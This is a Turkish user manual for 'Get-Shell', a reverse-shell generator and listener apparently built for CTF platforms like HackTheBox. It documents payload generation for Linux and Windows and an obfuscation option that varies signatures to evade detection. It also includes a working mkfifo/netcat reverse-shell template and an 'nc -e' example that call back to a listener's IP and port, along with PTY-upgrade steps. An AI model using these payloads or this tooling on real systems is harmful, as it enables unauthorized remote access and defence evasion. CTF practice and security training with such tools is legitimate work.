# Get-Shell — Kullanım Kılavuzu

Modüler CTF reverse-shell üreteci ve dinleyicisi.

---

## ⚠️ Önce Oku: "unrecognized arguments" Hatasını Önleme

Argparse her bayrağı **belirli bir alt-komuta (subcommand)** bağlar. Yanlış komuta verirseniz hata alırsınız.

| Bayrak | Sadece şu komutta geçerli |
|---|---|
| `--lip`, `-i`, `--iface`, `--auto-ip`, `--lport`, `--obfuscate`, `--copy`, `--listen`, `--upgrade`, `--lhost` | `gen` |
| `--lhost`, `--lport`, `--upgrade` | `listen` |
| `--os`, `--category` | `list` |
| (yok) | `ifaces` |

**Yanlış:** `python getshell.py --listen --lport 4444` *(üst seviyede `--listen` yok)*
**Doğru:** `python getshell.py listen --lport 4444`

**Yanlış:** `python getshell.py gen bash_tcp 4444` *(positional port yok; `--lport` lazım)*
**Doğru:** `python getshell.py gen bash_tcp --lport 4444`

---

## 1. Kurulum

```bash
# Kod klasörüne gir
cd Get-Shell

# Tüm bağımlılıklar OPSİYONEL — eksik olanlarda sessizce devre dışı kalır
pip install -r requirements.txt
```

Bağımlılıklar:
- **colorama** — renkli terminal çıktısı (yoksa düz metin)
- **pyperclip** — `--copy` flag'i (yoksa elle kopyala)
- **psutil** — `-i <iface>` interface lookup (yoksa `--lip` ver)

---

## 2. 30 Saniyelik Hızlı Başlangıç

```bash
# 1) Hangi payload'lar var?
python getshell.py list

# 2) Bir payload üret + aynı anda dinleyiciyi başlat
python getshell.py gen bash_tcp --lport 4444 --listen --upgrade

# 3) Üstte yazılan payload'ı kurban makinede çalıştır → shell düşer.
```

---

## 3. Komut Referansı

Tüm komutlar şu kalıbı takip eder:

```
python getshell.py <komut> [bayraklar...]
```

Komutlar: `list`, `gen`, `listen`, `ifaces`.

---

### 3.1 `list` — Payload Kataloğunu Göster

```bash
python getshell.py list [--os linux|windows|any] [--category terminal|web|...]
```

| Bayrak | Tip | Varsayılan | Açıklama |
|---|---|---|---|
| `--os` | choice | (filtre yok) | Belirli işletim sistemine göre filtrele |
| `--category` | string | (filtre yok) | Kategoriye göre filtrele (`terminal`, `web`, ...) |

**Örnekler:**
```bash
python getshell.py list
python getshell.py list --os linux
python getshell.py list --os windows --category terminal
```

---

### 3.2 `gen` — Payload Üret (ve isteğe bağlı dinle)

```bash
python getshell.py gen <name> --lport <port>
                              [--lip <ip> | -i <iface> | --auto-ip]
                              [--obfuscate] [--copy]
                              [--listen [--upgrade] [--lhost <bind>]]
```

| Bayrak | Tip | Zorunlu | Açıklama |
|---|---|---|---|
| `name` (positional) | string | ✅ | Payload adı. `list` ile gör. |
| `--lport` | int | ✅ | Dinleyici portu (payload'a gömülür) |
| `--lip` | string | ❌ | LHOST IP. Verilmezse otomatik tespit |
| `-i`, `--iface` | string | ❌ | Auto-IP için interface (örn. `tun0`, `eth0`) — psutil gerektirir |
| `--auto-ip` | bayrak | ❌ | Auto-detect'i zorla (zaten `--lip` yoksa varsayılan davranış) |
| `--obfuscate` | bayrak | ❌ | Junk kod enjekte et + signature'ı varyasyona uğrat |
| `--copy` | bayrak | ❌ | Üretilen payload'ı panoya kopyala (pyperclip gerektirir) |
| `--listen` | bayrak | ❌ | **Üretimden sonra** dinleyiciyi `--lport`'ta başlat |
| `--upgrade` | bayrak | ❌ | `--listen` ile birlikte: bağlantı gelince PTY upgrade gönder |
| `--lhost` | string | ❌ | `--listen` ile birlikte: bind adresi (varsayılan `0.0.0.0`) |

**LIP çözümleme öncelik sırası:**
1. `--lip <ip>` verildiyse → onu kullan
2. `-i <iface>` verildiyse → psutil ile interface'in IPv4'ünü al
3. Hiçbiri yoksa → varsayılan route'un IP'si (`socket` ile)

**Örnekler:**

```bash
# En temel: IP otomatik, port 4444
python getshell.py gen bash_tcp --lport 4444

# HackTheBox tarzı: tun0 üzerinden
python getshell.py gen python_pty -i tun0 --lport 9001

# Manuel IP + obfuscation + panoya kopyala
python getshell.py gen powershell_obfuscated --lip 10.10.14.5 --lport 443 --obfuscate --copy

# Tek komutta: payload üret + listener başlat + PTY upgrade
python getshell.py gen bash_tcp -i tun0 --lport 4444 --listen --upgrade

# Belirli bir interface'e bind et (örn. sadece tun0'a)
python getshell.py gen bash_tcp --lip 10.10.14.5 --lport 4444 --listen --lhost 10.10.14.5
```

---

### 3.3 `listen` — Sadece Dinleyici Başlat

Payload üretmeden, hazır bir payload için dinleyici açmak istersen:

```bash
python getshell.py listen --lport <port> [--lhost <bind>] [--upgrade]
```

| Bayrak | Tip | Zorunlu | Açıklama |
|---|---|---|---|
| `--lport` | int | ✅ | Dinlenecek port |
| `--lhost` | string | ❌ | Bind adresi (varsayılan `0.0.0.0`) |
| `--upgrade` | bayrak | ❌ | Bağlantı gelince otomatik PTY upgrade payload'ı gönder |

**Davranış:**
- Tek bağlantı kabul eder (CTF için yeterli).
- İki daemon thread: socket → stdout, stdin → socket.
- `Ctrl+C` ile temiz çıkış (traceback yok).
- `--upgrade` ile şu satır gönderilir: `python3 -c 'import pty; pty.spawn("/bin/bash")'`

**Örnekler:**
```bash
python getshell.py listen --lport 4444
python getshell.py listen --lport 4444 --upgrade
python getshell.py listen --lhost 10.10.14.5 --lport 4444 --upgrade
```

**PTY upgrade sonrası tam interaktif shell için:**
```bash
# Listener içinde Ctrl+Z ile background'a al, sonra:
stty raw -echo; fg
# Enter Enter
export TERM=xterm-256color
stty rows 50 cols 200
```

---

### 3.4 `ifaces` — Yerel Ağ Arayüzlerini Listele

```bash
python getshell.py ifaces
```

Argüman almaz. psutil yüklü değilse uyarı verir. Hangi interface'in hangi IPv4'e sahip olduğunu görüp `-i` için doğru ismi seçmek için kullan.

---

## 4. Yaygın Senaryolar

### 4.1 HackTheBox / TryHackMe — En Hızlı Yol
```bash
python getshell.py gen bash_tcp -i tun0 --lport 4444 --listen --upgrade --copy
```
Bu tek komut: VPN IP'sini bul → bash_tcp payload üret → panoya kopyala → 4444'te dinleyiciyi başlat → bağlantı gelince PTY'yi otomatik yükselt.

### 4.2 Windows Hedef
```bash
python getshell.py gen powershell_obfuscated -i tun0 --lport 4444 --obfuscate --copy
# Ayrı bir terminalde:
python getshell.py listen --lport 4444
```
*(`--upgrade` Linux PTY için, Windows'ta gönderme.)*

### 4.3 Sadece Payload Lazım, Listener Zaten Var
```bash
python getshell.py gen python_pty --lip 10.10.14.5 --lport 9001 --copy
# nc -lvnp 9001 zaten ayrı bir yerde çalışıyor.
```

### 4.4 Aynı Payload'ı Tekrar Üret (Yeni Random Var'lar İle)
Her `gen` çağrısı **yeni** random identifier'lar üretir. Aynı komutu tekrar çalıştırmak yeter — hash/signature değişir.

---

## 5. Sorun Giderme

### "unrecognized arguments: --listen"
**Sebep:** `--listen`'i yanlış komutta kullandın.
**Çözüm:** `gen` veya `listen` alt-komutunun arkasına yaz:
```bash
# Yanlış
python getshell.py --listen --lport 4444
# Doğru (üretmeden dinle)
python getshell.py listen --lport 4444
# Doğru (üret + dinle)
python getshell.py gen bash_tcp --lport 4444 --listen
```

### "the following arguments are required: --lport"
`--lport` her zaman zorunlu. Unutma.

### "Could not resolve interface 'tun0'"
1. psutil yüklü mü? → `pip install psutil`
2. Interface adı doğru mu? → `python getshell.py ifaces` ile gör
3. Çalışmıyorsa fallback: `--lip <ip>` ile elle ver

### "Clipboard copy unavailable"
pyperclip eksik (veya Linux'ta xclip/xsel yok).
- Windows: `pip install pyperclip` yeter
- Linux: `sudo apt install xclip` veya `xsel` ek olarak gerekebilir
- Alternatif: payload zaten ekrana basılıyor, elle kopyala

### "Could not bind 0.0.0.0:4444"
Port zaten kullanımda. Başka bir process'i kapat ya da farklı port seç.

### Listener bağlantı alınca hemen kapanıyor
Karşı taraftaki shell hızlıca exit etmiş olabilir. Payload'ı doğru kopyaladığından, IP ve port'un hedefe **erişilebilir** olduğundan emin ol (firewall, NAT, routing).

### Renkli çıktı yok
colorama yüklü değil → `pip install colorama`. Tool yine de çalışır, sadece renksiz.

---

## 6. Yeni Payload Ekleme (Plugin Sistemi)

3 adımda yeni payload ekleyebilirsin — kod değişikliği gerekmez, sadece dosya at.

**Adım 1:** `payloads/<os>/<name>.py` dosyası oluştur.

```python
# payloads/linux/nc_mkfifo.py
"""Netcat + mkfifo reverse shell (nc -e bayrağı kapalı sistemler için)."""

from payloads.base import Payload


class NcMkfifo(Payload):
    name        = "nc_mkfifo"
    os          = "linux"
    category    = "terminal"
    description = "mkfifo + nc reverse shell. -e flag'i olmayan netcat'lerde çalışır."
    language    = "bash"

    vars = ["VAR_F"]

    template = (
        "rm /tmp/{{VAR_F}};mkfifo /tmp/{{VAR_F}};"
        "cat /tmp/{{VAR_F}}|/bin/bash -i 2>&1|"
        "nc {{LIP}} {{LPORT}} >/tmp/{{VAR_F}}"
    )
```

**Adım 2:** Hiçbir yere import etmeye gerek yok. Loader otomatik bulur.

**Adım 3:** Doğrula:
```bash
python getshell.py list                                # listede görmeli
python getshell.py gen nc_mkfifo --lport 4444         # üretmeli
```

### Payload Sözleşmesi (Plugin Contract)

| Alan | Tip | Zorunlu | Notlar |
|---|---|---|---|
| `name` | str | ✅ | CLI'da kullanılan ad. Eşsiz olmalı. |
| `os` | str | ✅ | `"linux"`, `"windows"`, `"any"` |
| `category` | str | ✅ | `"terminal"`, `"web"`, `"staged"`, ... |
| `description` | str | ✅ | `list` çıktısında görünür |
| `template` | str | ✅ | `{{LIP}}`, `{{LPORT}}`, `{{VAR_*}}` placeholder'larıyla |
| `vars` | list | ❌ | Random doldurulacak placeholder isimleri (`{{}}` olmadan) |
| `language` | str | ❌ | `"bash"`, `"powershell"`, `"python"`, `"cmd"` — obfuscator için |
| `render(lip, lport, obfuscate)` | metod | ❌ | Tam kontrol istersen override et |

### Placeholder Mantığı

`render()` çağrısında:
1. Her `{{VAR_X}}` **TEK** bir random identifier'la değiştirilir; aynı `{{VAR_X}}` template içinde birden fazla geçerse hepsi aynı değeri alır.
2. Sonra `{{LIP}}` ve `{{LPORT}}` doldurulur.
3. `--obfuscate` verildiyse `inject_junk()` çalışır (sadece `language` doğru ayarlıysa).

**Örnek:**
```python
template = "echo {{VAR_X}} && nc {{LIP}} {{LPORT}} -e $({{VAR_X}})"
vars = ["VAR_X"]
# Render -> "echo aB7kQ2 && nc 10.0.0.1 4444 -e $(aB7kQ2)"
```

---

## 7. Proje Yapısı (Hatırlatma)

```
Get-Shell/
├── getshell.py              # CLI entry point
├── requirements.txt         # Tüm dep'ler opsiyonel
├── core/
│   ├── loader.py            # Plugin keşfi (importlib)
│   ├── obfuscator.py        # random_var + inject_junk
│   ├── network.py           # IP / interface çözümleme
│   ├── ui.py                # colorama wrapper + clipboard
│   └── tips.py              # Post-ex ipuçları
├── payloads/
│   ├── base.py              # Payload base class
│   ├── linux/
│   │   ├── bash_tcp.py
│   │   └── python_pty.py
│   └── windows/
│       └── powershell_obfuscated.py
└── listeners/
    └── tcp_listener.py      # Multi-threaded socket listener
```

---

## 8. Genel Bayrak Hızlı Kart (Cheat-Sheet)

```text
LİSTELE
  list                          tüm payload'lar
  list --os linux               sadece Linux
  list --category terminal      sadece terminal kategori

ÜRET
  gen <name> --lport <p>                  IP otomatik
  gen <name> --lip <ip> --lport <p>       manuel IP
  gen <name> -i tun0 --lport <p>          interface'den IP
  gen <name> --lport <p> --obfuscate      junk kod ekle
  gen <name> --lport <p> --copy           panoya kopyala
  gen <name> --lport <p> --listen         üret + dinle
  gen <name> --lport <p> --listen --upgrade   üret + dinle + PTY upgrade

DİNLE (sadece listener)
  listen --lport <p>                      basit dinleyici
  listen --lport <p> --upgrade            bağlantıda PTY upgrade
  listen --lhost <ip> --lport <p>         belirli IP'ye bind

ARAYÜZ
  ifaces                        psutil ile IPv4 listesi
```

İyi avlar! 🐚
